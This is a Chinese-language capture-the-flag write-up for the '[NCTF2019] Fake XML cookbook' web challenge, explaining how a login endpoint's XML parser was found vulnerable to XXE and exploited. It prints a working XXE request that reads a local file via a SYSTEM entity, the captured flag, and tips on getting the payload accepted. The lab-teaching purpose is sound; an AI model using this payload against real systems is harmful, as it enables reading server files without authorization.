# [NCTF2019] Fake XML cookbook · XXE 直接读文件

- 日期：2026-11-12（连刷 20 题 · 第 15 题）
- 方向：Web / XXE（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{15331ba8-a364-4f70-871c-955c88f561f9}`

## 信号

1. 首页是登录页，前端 `$.ajax({url:"doLogin.php"})` 提交 XML。
2. `GET /doLogin.php` 返回 `DOMDocument::loadXML(): Empty string supplied as input`——**空 body 报错**，说明它读的是 `php://input` 并按 XML 解析。

## 假设与排序

- **H1**：解析器允许外部实体 → XXE 直读 → 先验最高（错误里直接出现 `DOMDocument`）。
- H2：XPath 注入 → 也是 DOM 系，但需要先确认是否用 XPath 查用户，优先级低。
- H3：SQL 注入 → `simplexml_import_dom` 说明走 XML 对象，排除。

## 验证

```http
POST /doLogin.php
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag">]>
<user><username>&xxe;</username><password>1</password></user>
```

响应：`<result><code>0</code><msg>CTF2{15331ba8-...}</msg></result>`

## 突破口

`Content-Type: application/xml` 是开关。不设它，PHP 不把 body 当 input 流读，会一直返回"空串"——这不是"XXE 不生效"，而是根本没进解析器。

## 陷阱

- 用 `-d` 传 body 时 curl 会默认加 `application/x-www-form-urlencoded`，必须显式 `-H` 覆盖，或 `--data-binary` + `-H`。
- 实体名可以随便起（`xxe`/`file`/`x`），关键是 `&name;` 出现在**会被回显的节点**里。
